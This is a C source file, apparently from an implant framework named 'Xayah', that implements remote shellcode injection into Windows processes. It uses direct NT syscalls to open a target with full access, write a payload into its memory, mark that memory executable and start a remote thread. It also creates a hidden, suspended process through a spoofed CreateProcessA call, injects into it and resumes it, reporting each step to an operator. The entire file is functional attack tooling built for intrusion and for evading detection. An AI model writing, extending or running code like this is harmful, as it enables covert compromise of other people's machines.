/*
 * Inject.c: Builtin remote shellcode injection (classic Nt* path).
 * Never allocates RWX; RW -> write -> RX -> thread.
 */

#include <Xayah.h>
#include <Inject.h>
#include <Syscall.h>
#include <Tasks.h>
#include <Memory.h>
#include <Evasion.h>

static XAYAH PCHAR SpawnPathDup( PCHAR Path, DWORD Len, PCHAR *HeapPath )
{
    PCHAR App = Path;
    *HeapPath = NULL;
    if ( ! App || Len == 0 )
        return XStrDup( XS_SPAWN_DEFAULT );
    if ( Len > 0 && App[ Len - 1 ] == '\0' )
        return App;
    *HeapPath = (PCHAR)NtHeapAlloc( Len + 1 );
    if ( ! *HeapPath )
        return NULL;
    MemCopy( *HeapPath, App, Len );
    ( *HeapPath )[ Len ] = '\0';
    return *HeapPath;
}

#ifndef InitializeObjectAttributes
#define InitializeObjectAttributes( p, n, a, r, s ) { \
    (p)->Length = sizeof( OBJECT_ATTRIBUTES );        \
    (p)->RootDirectory = (r);                         \
    (p)->Attributes = (a);                            \
    (p)->ObjectName = (n);                            \
    (p)->SecurityDescriptor = (s);                    \
    (p)->SecurityQualityOfService = NULL;             \
}
#endif

#ifndef PROCESS_ALL_ACCESS
#define PROCESS_ALL_ACCESS 0x001FFFFF
#endif

#ifndef THREAD_ALL_ACCESS
#define THREAD_ALL_ACCESS 0x001FFFFF
#endif

XAYAH VOID InjectFillApi( PXINJECT_API Api )
{
    if ( ! Api ) return;
    Api->NtOpenProcess            = SysNtOpenProcess;
    Api->NtClose                  = SysNtClose;
    Api->NtAllocateVirtualMemory  = SysNtAllocateVirtualMemory;
    Api->NtWriteVirtualMemory     = SysNtWriteVirtualMemory;
    Api->NtProtectVirtualMemory   = SysNtProtectVirtualMemory;
    Api->NtCreateThreadEx         = SysNtCreateThreadEx;
    Api->NtFreeVirtualMemory      = SysNtFreeVirtualMemory;
    Api->TransmitPrintf           = TransmitPrintf;
}

XAYAH VOID SpawnFillApi( PXSPAWN_API Api )
{
    NAMESPACE_XAYAH
    if ( ! Api ) return;
    InjectFillApi( &Api->Inject );
    Api->CreateProcessA = Instance->Win32.CreateProcessA;
    Api->ResumeThread   = Instance->Win32.ResumeThread;
}

/* Shared body used by builtin and (via same logic) loadable modules. */
static XAYAH DWORD InjectViaApi(
    PXINJECT_API Api,
    DWORD        Pid,
    BOOL         x64,
    PVOID        Payload,
    SIZE_T       Size,
    UINT64       Offset,
    PVOID        Argv,
    SIZE_T       Argc,
    DWORD        Flags
) {
    HANDLE            Process  = NULL;
    HANDLE            Thread   = NULL;
    CLIENT_ID         Client   = { 0 };
    OBJECT_ATTRIBUTES ObjAttr  = { 0 };
    NTSTATUS          NtStatus = STATUS_SUCCESS;
    DWORD             Status   = 0;
    PVOID             Memory   = NULL;
    SIZE_T            Region   = Size;
    SIZE_T            Written  = 0;
    ULONG             OldProt  = 0;
    PVOID             ProtBase = NULL;
    SIZE_T            ProtSize = 0;

    (void)x64;
    (void)Argv;
    (void)Argc;
    (void)Flags;

    if ( ! Api || ! Payload || Size == 0 || Offset >= Size )
        return 1;

    InitializeObjectAttributes( &ObjAttr, NULL, 0, NULL, NULL );
    Client.UniqueProcess = (HANDLE)(ULONG_PTR)Pid;
    Client.UniqueThread  = NULL;

    NtStatus = Api->NtOpenProcess(
        &Process, PROCESS_ALL_ACCESS, &ObjAttr, &Client );
    if ( ! NT_SUCCESS( NtStatus ) ) {
        if ( Api->TransmitPrintf )
            Api->TransmitPrintf( XAYAH_CB_ERROR, "inject: open process failed", 27 );
        return 1;
    }

    if ( Api->TransmitPrintf )
        Api->TransmitPrintf( XAYAH_CB_INFO, "inject: process opened", 22 );

    NtStatus = Api->NtAllocateVirtualMemory(
        Process, &Memory, 0, &Region,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE );
    if ( ! NT_SUCCESS( NtStatus ) || ! Memory ) {
        if ( Api->TransmitPrintf )
            Api->TransmitPrintf( XAYAH_CB_ERROR, "inject: alloc failed", 20 );
        Status = 1;
        goto CLEANUP;
    }

    Written = Size;
    NtStatus = Api->NtWriteVirtualMemory(
        Process, Memory, Payload, Size, &Written );
    if ( ! NT_SUCCESS( NtStatus ) ) {
        if ( Api->TransmitPrintf )
            Api->TransmitPrintf( XAYAH_CB_ERROR, "inject: write failed", 20 );
        Status = 1;
        goto CLEANUP;
    }

    ProtBase = Memory;
    ProtSize = Size;
    NtStatus = Api->NtProtectVirtualMemory(
        Process, &ProtBase, &ProtSize, PAGE_EXECUTE_READ, &OldProt );
    if ( ! NT_SUCCESS( NtStatus ) ) {
        if ( Api->TransmitPrintf )
            Api->TransmitPrintf( XAYAH_CB_ERROR, "inject: protect RX failed", 25 );
        Status = 1;
        goto CLEANUP;
    }

    NtStatus = Api->NtCreateThreadEx(
        &Thread, THREAD_ALL_ACCESS, NULL, Process,
        (PVOID)( (PBYTE)Memory + (SIZE_T)Offset ),
        NULL, 0, 0, 0, 0, NULL );
    if ( ! NT_SUCCESS( NtStatus ) ) {
        if ( Api->TransmitPrintf )
            Api->TransmitPrintf( XAYAH_CB_ERROR, "inject: thread create failed", 28 );
        Status = 1;
        goto CLEANUP;
    }

    if ( Api->TransmitPrintf )
        Api->TransmitPrintf( XAYAH_CB_GOOD, "inject: thread started", 22 );

CLEANUP:
    if ( Status && Memory ) {
        SIZE_T Zero = 0;
        Api->NtFreeVirtualMemory( Process, &Memory, &Zero, MEM_RELEASE );
    }
    if ( Thread )
        Api->NtClose( Thread );
    if ( Process )
        Api->NtClose( Process );
    return Status;
}

XAYAH DWORD InjectRemote(
    DWORD  Pid,
    BOOL   x64,
    PVOID  Payload,
    SIZE_T Size,
    UINT64 Offset,
    PVOID  Argv,
    SIZE_T Argc,
    DWORD  Flags
) {
    XINJECT_API Api;
    InjectFillApi( &Api );
    return InjectViaApi( &Api, Pid, x64, Payload, Size, Offset, Argv, Argc, Flags );
}

XAYAH DWORD SpawnRemote(
    PCHAR  SpawnTo,
    DWORD  SpawnToLen,
    BOOL   x64,
    PVOID  Payload,
    SIZE_T Size,
    UINT64 Offset,
    PVOID  Argv,
    SIZE_T Argc,
    DWORD  Flags
) {
    NAMESPACE_XAYAH
    STARTUPINFOA        Si  = { sizeof( STARTUPINFOA ) };
    PROCESS_INFORMATION Pi  = { 0 };
    DWORD               St  = 0;
    PCHAR               App = NULL;
    PCHAR               Dup = NULL;

    (void)x64;
    (void)Argv;
    (void)Argc;
    (void)Flags;

    if ( ! Payload || Size == 0 || Offset >= Size )
        return 1;

    App = SpawnPathDup( SpawnTo, SpawnToLen, &Dup );
    if ( ! App ) {
        TransmitOutput( XAYAH_CB_ERROR, "spawn: path alloc failed", 24 );
        return 1;
    }

    if ( ! SpoofCreateProcessA(
            App, NULL, NULL, NULL, FALSE,
            CREATE_SUSPENDED | CREATE_NO_WINDOW,
            NULL, NULL, &Si, &Pi ) )
    {
        TransmitOutput( XAYAH_CB_ERROR, "spawn: CreateProcess failed", 27 );
        St = 1;
        goto DONE;
    }

    TransmitOutput( XAYAH_CB_INFO, "spawn: process created", 22 );

    St = InjectRemote( Pi.dwProcessId, x64, Payload, Size, Offset, Argv, Argc, Flags );
    if ( St != 0 ) {
        Instance->Win32.TerminateProcess( Pi.hProcess, 1 );
        goto DONE;
    }

    if ( Instance->Win32.ResumeThread && Instance->Win32.ResumeThread( Pi.hThread ) == (DWORD)-1 ) {
        TransmitOutput( XAYAH_CB_ERROR, "spawn: resume failed", 20 );
        Instance->Win32.TerminateProcess( Pi.hProcess, 1 );
        St = 1;
    }

DONE:
    if ( Pi.hThread )
        Instance->Win32.CloseHandle( Pi.hThread );
    if ( Pi.hProcess )
        Instance->Win32.CloseHandle( Pi.hProcess );
    if ( Dup ) {
        UINT32 dlen = (UINT32)StringLengthA( Dup );
        if ( dlen ) RtlSecureZeroMemory( Dup, dlen );
        NtHeapFree( Dup );
    } else if ( App != SpawnTo && App ) {
        UINT32 dlen = (UINT32)StringLengthA( App );
        if ( dlen ) RtlSecureZeroMemory( App, dlen );
        NtHeapFree( App );
    }
    return St;
}
